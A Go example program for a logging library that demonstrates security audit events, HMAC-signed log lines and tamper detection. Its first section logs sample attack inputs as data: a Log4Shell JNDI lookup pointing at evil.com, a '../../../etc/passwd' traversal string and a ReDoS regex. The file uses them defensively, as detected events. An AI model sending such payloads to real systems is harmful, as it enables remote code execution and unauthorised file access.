package main

import (
	"fmt"
	"os"
	"strings"
	"time"

	"github.com/cybergodev/dd"
)

// Audit & Integrity - Security Audit Logging and Log Integrity Verification
//
// Topics covered:
// 1. Audit logger for security events
// 2. Log integrity signing with HMAC
// 3. Signature verification and tamper detection
// 4. Integration: automatic audit events on logger redactions (Config.Audit)
// 5. Signed audit trail: IntegritySigner wired into AuditConfig
//
// NOTE: constructor errors are ignored (logger, _) for brevity in these examples;
// see 07_convenience for error-handling patterns.
func main() {
	fmt.Println("=== DD Audit & Integrity ===")

	section1AuditLogging()
	section2IntegritySigning()
	section3Verification()
	section4AuditIntegration()
	section5SignedAuditTrail()

	fmt.Println("\n✅ Audit & Integrity examples completed!")
}

// Section 1: Audit logging for security events
func section1AuditLogging() {
	fmt.Println("1. Audit Logging")
	fmt.Println("-----------------")

	// Create audit logger with default configuration
	// By default, outputs to stderr in JSON format
	cfg := dd.DefaultAuditConfig()
	cfg.Output = os.Stdout // Redirect to stdout for demo
	cfg.JSONFormat = true

	auditLogger, err := dd.NewAuditLogger(cfg)
	if err != nil {
		fmt.Printf("  Error creating audit logger: %v\n", err)
		return
	}
	defer func() { _ = auditLogger.Close() }() // best-effort cleanup

	// Log security events using helper methods
	auditLogger.LogSensitiveDataRedaction(
		"password=*", // pattern
		"password",   // field name
		"Password field was redacted in user input",
	)

	auditLogger.LogPathTraversalAttempt(
		"../../../etc/passwd",
		"Path traversal attempt blocked in file upload",
	)

	auditLogger.LogSecurityViolation(
		"LOG4SHELL",
		"Potential Log4Shell pattern detected",
		map[string]any{
			"input":     "${jndi:ldap://evil.com/a}",
			"source_ip": "192.168.1.100",
		},
	)

	// The Log* helpers fix their own event type and severity; construct an
	// AuditEvent directly for full control (severity, metadata, pattern).
	auditLogger.Log(dd.AuditEvent{
		Type:     dd.AuditEventReDoSAttempt,
		Severity: dd.AuditSeverityCritical,
		Message:  "Catastrophic backtracking pattern rejected",
		Pattern:  `(a+)+$`,
		Metadata: map[string]any{"source_ip": "10.0.0.5", "input_len": 4096},
	})

	// Allow async processing
	time.Sleep(100 * time.Millisecond)

	// Get audit statistics
	stats := auditLogger.Stats()
	fmt.Printf("\n  Total events: %d\n", stats.TotalEvents)
	fmt.Printf("  By type: %v\n", stats.ByType)

	fmt.Println()
}

// Section 2: Log integrity signing
func section2IntegritySigning() {
	fmt.Println("2. Log Integrity Signing")
	fmt.Println("-------------------------")

	// Create integrity config with a secret key
	// IMPORTANT: In production, use a securely generated key (32+ bytes)
	// and store it securely (e.g., environment variable, secret manager)
	integrityCfg, err := dd.DefaultIntegrityConfigSafe()
	if err != nil {
		fmt.Printf("  Error creating integrity config: %v\n", err)
		return
	}

	// Create signer
	signer, err := dd.NewIntegritySigner(integrityCfg)
	if err != nil {
		fmt.Printf("  Error creating signer: %v\n", err)
		return
	}

	// Sign log messages
	message := "User login successful"
	signature := signer.Sign(message)
	fmt.Printf("  Original: %s\n", message)
	fmt.Printf("  Signature: %s\n", signature)

	// Sign structured log with fields
	fields := []dd.Field{
		dd.String("user_id", "12345"),
		dd.String("action", "login"),
		dd.Time("timestamp", time.Now()),
	}
	signedMessage := signer.SignFields("Audit event", fields)
	fmt.Printf("  Signed with fields: %s\n", signedMessage[:min(50, len(signedMessage))]+"...")

	fmt.Println()
}

// Section 3: Signature verification
func section3Verification() {
	fmt.Println("3. Signature Verification")
	fmt.Println("--------------------------")

	// Create signer with known key for verification demo
	secretKey := []byte("demo-secret-key-must-be-32-bytes-long!!")
	integrityCfg := dd.IntegrityConfig{
		SecretKey:        secretKey,
		HashAlgorithm:    dd.HashAlgorithmSHA256,
		IncludeTimestamp: true,
		IncludeSequence:  true,
		SignaturePrefix:  "[SIG:",
	}

	signer, _ := dd.NewIntegritySigner(integrityCfg)

	// Sign a message
	message := "Critical audit event: admin access granted"
	signedEntry := message + signer.Sign(message)
	fmt.Printf("  Signed entry: %s\n", signedEntry[:min(60, len(signedEntry))]+"...")

	// Verify the signature
	result := dd.VerifyAuditEvent(signedEntry, signer)
	if result.Valid {
		fmt.Println("  ✓ Signature is VALID")
		if result.Event != nil {
			fmt.Printf("  Event type: %d\n", result.Event.Type)
		}
	} else {
		fmt.Printf("  ✗ Signature INVALID: %s\n", result.Error)
	}

	// Tampered message detection
	tampered := strings.Replace(signedEntry, "granted", "denied", 1)
	result = dd.VerifyAuditEvent(tampered, signer)
	if !result.Valid {
		fmt.Println("  ✓ Tampering detected correctly")
	}

	fmt.Println()
}

// Section 4: Audit integration — attach the audit logger to a regular Logger via Config.Audit.
// Security events (e.g.,
// sensitive-data redactions) are then recorded automatically whenever the logger filters something.
func section4AuditIntegration() {
	fmt.Println("4. Audit Integration (Config.Audit)")
	fmt.Println("------------------------------------")

	audit := dd.DefaultAuditConfig()
	audit.Output = os.Stdout // audit events to stdout for the demo (default: stderr)
	audit.JSONFormat = true

	cfg := dd.DefaultConfig()
	cfg.Security = dd.DefaultSecurityConfig()
	cfg.Audit = &audit

	logger, err := dd.New(cfg)
	if err != nil {
		fmt.Printf("  Error creating logger: %v\n", err)
		return
	}
	defer func() { _ = logger.Close() }() // also flushes and closes the internal audit logger (best-effort)

	// This redaction produces a filtered log entry AND an
	// AuditEventSensitiveDataRedacted audit record
	logger.InfoWith("User login",
		dd.String("user", "john"),
		dd.String("password", "secret123"),
	)

	// Audit events are processed asynchronously; give the buffer a moment
	time.Sleep(100 * time.Millisecond)

	fmt.Println("✓ Redaction above also emitted an audit event")
	fmt.Println()
}

// Section 5: Signed audit trail —
// wire an IntegritySigner into AuditConfig so every audit line carries an HMAC signature,
// then verify the trail end-to-end and detect tampering.
func section5SignedAuditTrail() {
	fmt.Println("5. Signed Audit Trail (Audit + IntegritySigner)")
	fmt.Println("-----------------------------------------------")

	// In production, load this key from a secret manager instead
	integrityCfg, err := dd.DefaultIntegrityConfigSafe()
	if err != nil {
		fmt.Printf("  Error creating integrity config: %v\n", err)
		return
	}
	signer, err := dd.NewIntegritySigner(integrityCfg)
	if err != nil {
		fmt.Printf("  Error creating signer: %v\n", err)
		return
	}

	// Capture signed audit output in a temp file for verification
	tmp, err := os.CreateTemp("", "dd-audit-*.log")
	if err != nil {
		fmt.Printf("  Error creating temp file: %v\n", err)
		return
	}
	defer func() { _ = os.Remove(tmp.Name()) }() // best-effort cleanup

	audit := dd.DefaultAuditConfig()
	audit.Output = tmp
	audit.IntegritySigner = signer // signs every audit line

	auditLogger, err := dd.NewAuditLogger(audit)
	if err != nil {
		fmt.Printf("  Error creating audit logger: %v\n", err)
		return
	}

	auditLogger.LogSecurityViolation(
		"BRUTE_FORCE",
		"5 failed logins for admin",
		map[string]any{"source_ip": "10.0.0.9"},
	)
	_ = auditLogger.Close() // Close drains the async event buffer
	_ = tmp.Close()         // best-effort: flush the OS handle before reading

	data, err := os.ReadFile(tmp.Name())
	if err != nil {
		fmt.Printf("  Error reading audit trail: %v\n", err)
		return
	}
	line := strings.SplitN(strings.TrimSpace(string(data)), "\n", 2)[0]

	// Verify the signed line
	result := dd.VerifyAuditEvent(line, signer)
	eventType := "unparsed"
	if result.Event != nil {
		eventType = result.Event.Type.String()
	}
	fmt.Printf("  Signed line: valid=%v, event=%s\n", result.Valid, eventType)

	// Tamper with the content and re-verify
	tampered := strings.Replace(line, "failed", "successful", 1)
	result = dd.VerifyAuditEvent(tampered, signer)
	fmt.Printf("  Tampered line: valid=%v (tampering detected)\n", result.Valid)
	fmt.Println()
}
